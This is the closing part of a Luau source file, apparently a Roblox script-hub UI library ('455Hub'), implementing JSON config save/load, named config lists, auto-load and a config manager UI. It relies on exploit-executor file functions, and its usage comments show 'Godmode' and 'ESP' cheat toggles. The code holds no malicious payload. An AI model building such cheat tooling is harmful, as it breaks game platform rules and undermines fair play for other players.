	function store.writeAutoload(enabled, name)
		if not (fs.writefile and fs.isfolder and fs.makefolder) then
			return false, "Your executor can't save files"
		end
		local text = enabled and ("on\n" .. _cleanConfigName(name)) or "off"
		local ok, err = pcall(function()
			if not fs.isfolder(folder) then fs.makefolder(folder) end
			fs.writefile(autoloadFile(), text)
		end)
		if not ok then return false, "Couldn't save: " .. tostring(err) end
		return true
	end

	return store
end
-- #endregion store

-- ============================================================
-- CONFIG SYSTEM  (Rayfield-style)
--
-- Usage:
--   local Cfg = Lib:CreateConfig("hi", "hi.json")
--   -- Option A: manual register then load
--   Cfg:Register("MyToggle",   toggleRef,   false)
--   Cfg:Register("MyDropdown", dropdownRef, "Option1")
--   Cfg:Register("MySlider",   sliderRef,   50)
--   Cfg:Register("MyKeybind",  keybindRef,  Enum.KeyCode.F)
--   Cfg:Load()   -- call after all Register() calls
--
--   -- Option B: Attach() — registers + wraps callback + auto-saves
--   local myToggle = Win:Toggle("Godmode", false,
--       Cfg:Attach("Godmode", nil, false, function(v) ... end))
--   Cfg:Attach("Godmode", myToggle, false)  -- call after to link ref
--   Cfg:Load()
--
--   -- Option C: one-liner Bind()
--   local myToggle = Win:Toggle("Godmode", false,
--       Cfg:Bind("Godmode", false, function(v) ... end))
--   -- then after: Cfg:Link("Godmode", myToggle)
--   Cfg:Load()
-- ============================================================
function Lib:CreateConfig(folderName: string, fileName: string)
	local CFG_FOLDER = folderName or "455Hub_Configs"
	-- the config that Save() / Load() use (nil once it has been deleted from the list)
	local currentName = _cleanConfigName(fileName or "config.json")
	if currentName == "" then currentName = "config" end
	local store = _newConfigStore(CFG_FOLDER, {
		isfolder = isfolder, makefolder = makefolder, isfile = isfile, readfile = readfile,
		writefile = writefile, listfiles = listfiles, delfile = delfile,
	})

	-- AUTO LOAD: while it is on, the config you load, save or create is remembered between runs, and the
	-- next run starts with it as the current config (so Config:Load() puts it on the controls)
	local autoLoad = false
	do
		local on, remembered = store.readAutoload()
		autoLoad = on
		if on and remembered and store.exists(remembered) then currentName = remembered end
	end
	-- every change of the current config goes through here, so auto load can remember it
	local function _setCurrent(name)
		currentName = name
		if autoLoad then store.writeAutoload(true, currentName) end
	end

	local _entries: {[string]: {ref: any, default: any}} = {}
	local HttpService = game:GetService("HttpService")

	local function _canUseFiles(): boolean
		return (writefile ~= nil) and (readfile ~= nil)
			and (isfile ~= nil) and (isfolder ~= nil) and (makefolder ~= nil)
	end

	local function _serialize(val: any): any
		local t = typeof(val)
		if t == "boolean" or t == "number" or t == "string" then
			return val
		elseif t == "EnumItem" then
			return { __type = "KeyCode", name = val.Name }
		elseif t == "table" then
			-- multi-dropdown returns {string}
			local out = {}
			for i, v in ipairs(val) do out[i] = v end
			return out
		end
		return nil
	end

	local function _deserialize(raw: any): any
		if type(raw) == "table" and raw.__type == "KeyCode" then
			local ok, kc = pcall(function()
				return (Enum.KeyCode :: any)[raw.name]
			end)
			return ok and kc or nil
		end
		return raw
	end

	-- current value of every registered element, ready for JSON
	local function _collect()
		local data = {}
		for key, entry in pairs(_entries) do
			local ref = entry.ref
			if ref and ref.Get then
				local ok, val = pcall(function() return ref:Get() end)
				if ok then
					local s = _serialize(val)
					if s ~= nil then data[key] = s end
				end
			end
		end
		return data
	end

	local function _encode()
		local ok, text = pcall(function() return HttpService:JSONEncode(_collect()) end)
		if not ok then return nil, "Couldn't turn the settings into a file" end
		return text
	end

	-- put saved values on the elements; anything missing falls back to its default
	local function _apply(data)
		for key, entry in pairs(_entries) do
			local ref = entry.ref
			if ref and ref.Set then
				local saved = data[key]
				if saved ~= nil then
					pcall(function() ref:Set(_deserialize(saved)) end)
				elseif entry.default ~= nil then
					pcall(function() ref:Set(entry.default) end)
				end
			end
		end
	end

	local Config = {}

	-- Register an element ref + default value under key
	function Config:Register(key: string, ref: any, default: any)
		_entries[key] = { ref = ref, default = default }
	end

	-- Link a ref to an already-registered key (use after Bind/callback creation)
	function Config:Link(key: string, ref: any)
		if _entries[key] then
			_entries[key].ref = ref
		else
			_entries[key] = { ref = ref, default = nil }
		end
	end

	-- Save all registered values to the current config (inside CFG_FOLDER)
	function Config:Save()
		if not _canUseFiles() or not currentName then return end
		local text, err = _encode()
		if text then
			local ok, werr = store.write(currentName, text)
			if ok then return end
			err = werr
		end
		warn("[455Hub Config] Save failed:", err)
	end

	-- Load saved values and apply to refs; falls back to defaults
	function Config:Load()
		if not _canUseFiles() or not currentName then
			for _, entry in pairs(_entries) do
				if entry.ref and entry.ref.Set and entry.default ~= nil then
					pcall(function() entry.ref:Set(entry.default) end)
				end
			end
			return
		end

		local data = {}
		local text = store.read(currentName)  -- nil when there is no file yet
		if text then
			local ok, decoded = pcall(function() return HttpService:JSONDecode(text) end)
			if ok and type(decoded) == "table" then
				data = decoded
			else
				warn("[455Hub Config] Load failed:", decoded)
			end
		end
		_apply(data)
	end

	-- Reset all to defaults and delete the saved file
	function Config:Reset()
		for _, entry in pairs(_entries) do
			if entry.ref and entry.ref.Set and entry.default ~= nil then
				pcall(function() entry.ref:Set(entry.default) end)
			end
		end
		if _canUseFiles() and currentName then
			store.delete(currentName)
		end
	end

	-- ---- config list: several named configs in the config folder ----

	-- name of the config Save() / Load() use right now (nil if none)
	function Config:Current() return currentName end

	function Config:SetCurrent(name)
		local n = _cleanConfigName(name)
		_setCurrent(n ~= "" and n or nil)
	end

	-- saved config names, A-Z
	function Config:List() return store.list() end

	-- same as List(); call it to pick up files added or removed outside the script
	function Config:Refresh() return store.list() end

	-- save the current values as <name>.json and make it the current config
	function Config:SaveAs(name)
		local text, err = _encode()
		if not text then return false, err end
		local ok, res = store.write(name, text)
		if not ok then return false, res end
		_setCurrent(res)
		return true, res
	end

	-- apply <name>.json to the elements and make it the current config
	function Config:LoadFrom(name)
		local text, err = store.read(name)
		if not text then return false, err end
		local ok, data = pcall(function() return HttpService:JSONDecode(text) end)
		if not ok or type(data) ~= "table" then return false, "Config file is damaged" end
		_apply(data)
		_setCurrent(_cleanConfigName(name))
		return true, currentName
	end

	function Config:Rename(old, new)
		local ok, res = store.rename(old, new)
		if not ok then return false, res end
		if currentName and _cleanConfigName(old) == currentName then _setCurrent(res) end
		return true, res
	end

	-- deleting the current config stops Save() from writing until you pick another one
	function Config:Delete(name)
		local ok, err = store.delete(name)
		if not ok then return false, err end
		if _cleanConfigName(name) == currentName then _setCurrent(nil) end
		return true
	end

	-- ---- auto load: start the next run with the config you were using ----

	-- is auto load on? (the manager's "Auto load config" toggle shows this)
	function Config:GetAutoLoad(): boolean return autoLoad end

	-- While it is on, the config you last loaded, saved or created is remembered (<folder>/autoload.txt)
	-- and the next run starts with it as the current config, so your script's Config:Load() applies it.
	-- Returns true  or  false, reason
	function Config:SetAutoLoad(on: boolean)
		on = on == true
		local ok, err = store.writeAutoload(on, currentName)
		if not ok then return false, err end
		autoLoad = on
		return true
	end

	--[[
		CreateManager: the config UI in one call, in four rows so the window stays short on a phone:
		a name box with a "Create config" button, the config list (pencil renames, X deletes, arrows
		refresh), "Load selected" | "Save to selected" side by side, and an "Auto load config" toggle.
		`target` is a window or a folder. Clicking a row only selects it; Load applies it.
		Auto load config: while it is on, the config you last loaded, saved or created is remembered and
		the next run of your script starts with it, so the Config:Load() in your script applies it.
		opts (optional): { title = "Configs", icon = "folder", icons = false }. icons = false leaves the
		list icon out (for a window that has none). Returns the list.

			local Cfg = Library:CreateConfig("MyHub", "default")
			-- ...create your elements and Cfg:Register / Cfg:Link them...
			Cfg:CreateManager(Window)
	]]
	function Config:CreateManager(target: any, opts: any)
		opts = opts or {}
		local useIcons = opts.icons ~= false
		local list: any = nil
		local function say(text: string, kind: string)
			if list then list:Status(text, kind) end
		end

		local nameRow: any = nil
		nameRow = target:InputRow("Name your config", "Create config", function(text: string)
			local ok, res = Config:SaveAs(text)
			if not ok then say(res or "Couldn't save", "error") return end
			nameRow:Clear()
			list:SetItems(Config:List())
			list:Set(res)
			say("Created " .. res, "ok")
		end)

		list = target:ConfigList(opts.title or "Configs", Config:List(), {
			onSelect  = function() end,   -- picking a row does nothing until Load or Save is pressed
			onRename  = function(old, new) return Config:Rename(old, new) end,
			onDelete  = function(name) return Config:Delete(name) end,
			onRefresh = function() return Config:Refresh() end,
			emptyText = "No configs yet. Name one above and press Create.",
		}, useIcons and (opts.icon or "folder") or nil)
		if Config:Current() then list:Set(Config:Current()) end

		target:ButtonRow("Load selected", function()
			local name = list:Get()
			if not name then say("Pick a config first", "error") return end
			local ok, err = Config:LoadFrom(name)
			if ok then say("Loaded " .. name, "ok") else say(err or "Couldn't load", "error") end
		end, "Save to selected", function()
			local name = list:Get()
			if not name then say("Pick a config first", "error") return end
			local ok, err = Config:SaveAs(name)
			if ok then say("Saved " .. name, "ok") else say(err or "Couldn't save", "error") end
		end)

		local autoRow: any = nil
		autoRow = target:Toggle("Auto load config", Config:GetAutoLoad(), function(on: boolean)
			local ok, err = Config:SetAutoLoad(on)
			if not ok then
				autoRow:Set(not on)   -- it could not be saved, so the toggle goes back
				say(err or "Couldn't change it", "error")
				return
			end
			if not on then say("Auto load off", "ok") return end
			local current = Config:Current()
			say(current and ("Auto load on: " .. current) or "Auto load on. Load or save a config to pick it", "ok")
		end, useIcons and "zap" or nil)

		return list
	end

	--[[
		AutoSave — register ref+default+callback, return wrapped callback
		that auto-saves after every change. Legacy helper.

		local myTgl = Win:Toggle("X", false, Cfg:AutoSave(nil,"X",false, function(v) end))
		Cfg:Link("X", myTgl)
		Cfg:Load()
	]]
	function Config:AutoSave(ref: any, key: string, default: any, callback: any)
		self:Register(key, ref, default)
		return function(val: any)
			if callback then pcall(callback, val) end
			task.defer(function() self:Save() end)
		end
	end

	--[[
		Bind — NEW Rayfield-style helper.
		Returns a callback wrapper that auto-saves; link the ref afterward.

		Example (Toggle):
			local myTgl = Win:Toggle("ESP", false,
			    Cfg:Bind("ESP", false, function(v) espEnabled = v end))
			Cfg:Link("ESP", myTgl)

		Example (Dropdown):
			local myDrop = Win:Dropdown("Team", {"Red","Blue"}, 
			    Cfg:Bind("Team", "Red", function(v) team = v end))
			Cfg:Link("Team", myDrop)

		Then call Cfg:Load() once after all Bind/Link calls.
	]]
	function Config:Bind(key: string, default: any, callback: any)
		-- pre-register with no ref yet; Link() fills it in after element is created
		if not _entries[key] then
			_entries[key] = { ref = nil, default = default }
		else
			_entries[key].default = default
		end
		return function(val: any)
			if callback then pcall(callback, val) end
			task.defer(function() self:Save() end)
		end
	end

	return Config
end

function Lib:Start()
	_loaded = true
	for _, fn in ipairs(_pendingShow) do fn() end
	_pendingShow = {}
	_reposition()
end

return Lib
